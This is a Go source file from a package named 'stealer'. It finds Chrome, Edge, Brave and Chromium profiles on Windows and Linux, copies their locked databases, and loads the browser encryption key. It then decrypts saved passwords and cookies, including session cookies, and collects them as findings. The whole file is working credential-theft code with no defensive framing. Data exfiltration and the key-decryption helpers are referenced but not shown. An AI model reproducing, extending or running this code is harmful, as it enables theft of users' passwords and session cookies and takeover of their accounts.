package stealer

import (
	"bytes"
	"context"
	"crypto/sha256"
	"database/sql"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strings"

	_ "modernc.org/sqlite"
)

type browserInstall struct {
	name     string
	userData string
}

func (h *harvester) browserInstalls() []browserInstall {
	var out []browserInstall
	if runtime.GOOS == "windows" {
		if h.opts.LocalAppData == "" {
			return nil
		}
		base := h.opts.LocalAppData
		out = append(out,
			browserInstall{"chrome", filepath.Join(base, "Google", "Chrome", "User Data")},
			browserInstall{"edge", filepath.Join(base, "Microsoft", "Edge", "User Data")},
			browserInstall{"brave", filepath.Join(base, "BraveSoftware", "Brave-Browser", "User Data")},
			browserInstall{"chromium", filepath.Join(base, "Chromium", "User Data")},
		)
		return out
	}
	if h.opts.Home == "" {
		return nil
	}
	cfg := filepath.Join(h.opts.Home, ".config")
	out = append(out,
		browserInstall{"chrome", filepath.Join(cfg, "google-chrome")},
		browserInstall{"chromium", filepath.Join(cfg, "chromium")},
		browserInstall{"edge", filepath.Join(cfg, "microsoft-edge")},
		browserInstall{"brave", filepath.Join(cfg, "BraveSoftware", "Brave-Browser")},
	)
	return out
}

// copySQLiteDB copies a browser SQLite database (plus WAL/SHM sidecars) to a
// private temp dir so a running browser's locks do not block reads.
func copySQLiteDB(src string) (dir string, dst string, err error) {
	dir, err = os.MkdirTemp("", "atomic-browser-*")
	if err != nil {
		return "", "", err
	}
	dst = filepath.Join(dir, filepath.Base(src))
	if err := copyFile(src, dst); err != nil {
		os.RemoveAll(dir)
		return "", "", err
	}
	for _, suffix := range []string{"-wal", "-shm"} {
		if _, err := os.Stat(src + suffix); err == nil {
			_ = copyFile(src+suffix, dst+suffix)
		}
	}
	return dir, dst, nil
}

func copyFile(src, dst string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.OpenFile(dst, os.O_CREATE|os.O_WRONLY|os.O_TRUNC, 0o600)
	if err != nil {
		return err
	}
	if _, err := io.Copy(out, in); err != nil {
		out.Close()
		return err
	}
	return out.Close()
}

// loadLocalStateKey extracts the DPAPI-protected OSCrypt key from Local State.
// On Linux it returns nil (legacy "v10" key derivation is used).
func loadLocalStateKey(userDataDir string) ([]byte, error) {
	data, err := os.ReadFile(filepath.Join(userDataDir, "Local State"))
	if err != nil {
		return nil, err
	}
	var ls struct {
		OSCrypt struct {
			EncryptedKey string `json:"encrypted_key"`
		} `json:"os_crypt"`
	}
	if err := json.Unmarshal(data, &ls); err != nil {
		return nil, err
	}
	if ls.OSCrypt.EncryptedKey == "" {
		return nil, fmt.Errorf("no os_crypt.encrypted_key in Local State")
	}
	return decodeOSCryptKey(ls.OSCrypt.EncryptedKey)
}

func (h *harvester) harvestBrowsers(ctx context.Context) {
	for _, inst := range h.browserInstalls() {
		if ctx.Err() != nil {
			return
		}
		entries, err := os.ReadDir(inst.userData)
		if err != nil {
			continue
		}
		key, keyErr := loadLocalStateKey(inst.userData)
		if keyErr != nil && runtime.GOOS == "windows" {
			// Legacy installs (pre-v80) encrypt each password with DPAPI alone.
			key = nil
		}
		for _, e := range entries {
			if ctx.Err() != nil {
				return
			}
			if !e.IsDir() {
				continue
			}
			profile := e.Name()
			if profile != "Default" && !strings.HasPrefix(profile, "Profile ") && profile != "Guest Profile" {
				continue
			}
			profileDir := filepath.Join(inst.userData, profile)
			if loginDB := filepath.Join(profileDir, "Login Data"); fileUsable(loginDB) {
				h.harvestLoginDB(ctx, inst.name, profile, loginDB, key)
			}
			if cookieDB := filepath.Join(profileDir, "Cookies"); fileUsable(cookieDB) {
				h.harvestCookiesDB(ctx, inst.name, profile, cookieDB, key)
			}
			if networkCookies := filepath.Join(profileDir, "Network", "Cookies"); fileUsable(networkCookies) {
				h.harvestCookiesDB(ctx, inst.name, profile, networkCookies, key)
			}
		}
	}
}

func fileUsable(p string) bool {
	fi, err := os.Stat(p)
	return err == nil && fi.Mode().IsRegular() && fi.Size() > 0
}

// stripCookieHostHash removes the 32-byte SHA-256(host_key) prefix that
// Chromium prepends to "v10" cookie plaintexts (cookie DB version >= 24).
func stripCookieHostHash(plain []byte, hostKey string) []byte {
	sum := sha256.Sum256([]byte(hostKey))
	if len(plain) >= 32 && bytes.Equal(plain[:32], sum[:]) {
		return plain[32:]
	}
	return plain
}

// harvestCookiesDB extracts decrypted cookies from a Chromium Cookies SQLite
// database. Cookie values use the same OSCrypt scheme as saved passwords.
func (h *harvester) harvestCookiesDB(ctx context.Context, browser, profile, cookieDB string, key []byte) {
	tmpDir, dst, err := copySQLiteDB(cookieDB)
	if err != nil {
		h.addErr("copy " + cookieDB + ": " + err.Error())
		return
	}
	defer os.RemoveAll(tmpDir)
	db, err := sql.Open("sqlite", dst)
	if err != nil {
		h.addErr("open " + cookieDB + ": " + err.Error())
		return
	}
	defer db.Close()
	rows, err := db.QueryContext(ctx, `SELECT host_key, name, path, encrypted_value, value, is_secure FROM cookies`)
	if err != nil {
		h.addErr("query " + cookieDB + ": " + err.Error())
		return
	}
	defer rows.Close()
	count := 0
	for rows.Next() {
		if count >= 5000 {
			h.rep.Truncated = true
			break
		}
		var host, name, path, value sql.NullString
		var enc []byte
		var secure sql.NullInt64
		if err := rows.Scan(&host, &name, &path, &enc, &value, &secure); err != nil {
			continue
		}
		count++
		plain := value.String
		note := "path=" + path.String
		if secure.Int64 != 0 {
			note += "; secure"
		}
		if len(enc) > 0 {
			dec, derr := decryptChromeBlob(enc, key)
			if derr != nil {
				note += "; decrypt failed: " + derr.Error()
				plain = ""
			} else {
				plain = string(stripCookieHostHash(dec, host.String))
			}
		}
		if plain == "" && !strings.Contains(note, "decrypt failed") {
			continue
		}
		h.add(Finding{
			Category: "browser_cookie", Source: cookieDB, Name: browser + "/" + profile,
			Username: name.String, URL: host.String, Secret: plain, Note: note,
		})
	}
	if err := rows.Err(); err != nil {
		h.addErr("rows " + cookieDB + ": " + err.Error())
	}
}

func (h *harvester) harvestLoginDB(ctx context.Context, browser, profile, loginDB string, key []byte) {
	tmpDir, dst, err := copySQLiteDB(loginDB)
	if err != nil {
		h.addErr("copy " + loginDB + ": " + err.Error())
		return
	}
	defer os.RemoveAll(tmpDir)
	db, err := sql.Open("sqlite", dst)
	if err != nil {
		h.addErr("open " + loginDB + ": " + err.Error())
		return
	}
	defer db.Close()
	rows, err := db.QueryContext(ctx, `SELECT origin_url, username_value, password_value FROM logins`)
	if err != nil {
		h.addErr("query " + loginDB + ": " + err.Error())
		return
	}
	defer rows.Close()
	count := 0
	for rows.Next() {
		if count >= 5000 {
			h.rep.Truncated = true
			break
		}
		var origin, username sql.NullString
		var blob []byte
		if err := rows.Scan(&origin, &username, &blob); err != nil {
			continue
		}
		count++
		note := ""
		password := ""
		if len(blob) > 0 {
			plain, derr := decryptChromeBlob(blob, key)
			if derr != nil {
				note = "decrypt failed: " + derr.Error()
			} else {
				password = string(plain)
			}
		}
		h.add(Finding{
			Category: "browser_password", Source: loginDB, Name: browser + "/" + profile,
			Username: username.String, URL: origin.String, Secret: password, Note: note,
		})
	}
	if err := rows.Err(); err != nil {
		h.addErr("rows " + loginDB + ": " + err.Error())
	}
}
